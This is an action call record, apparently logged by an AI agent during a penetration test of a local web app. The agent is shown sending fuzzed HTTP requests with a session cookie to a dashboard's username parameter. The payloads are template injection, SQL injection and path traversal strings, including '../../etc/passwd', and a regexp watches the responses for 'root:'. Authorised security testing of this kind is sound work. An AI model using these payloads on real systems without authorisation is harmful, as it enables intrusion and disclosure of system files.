# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"启用 fuzztag 后对 /dashboard?username= 发送 SSTI/SQLi 载荷","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1k4A.shJMgwm9HN1GNJ4G5UbiMarzpF0"},"max-body-size":300,"max-requests":6,"query":{"username":"{{params(payload)}}"},"regexp":"49|Welcome|root:","url":"http://127.0.0.1:32904/dashboard","variables":{"payload":["{{7*7}}","${7*7}","\u003c%= 7*7 %\u003e","' OR 1=1--","test'","../../etc/passwd"]}},"identifier":"inject_dashboard_username_v2"}
```

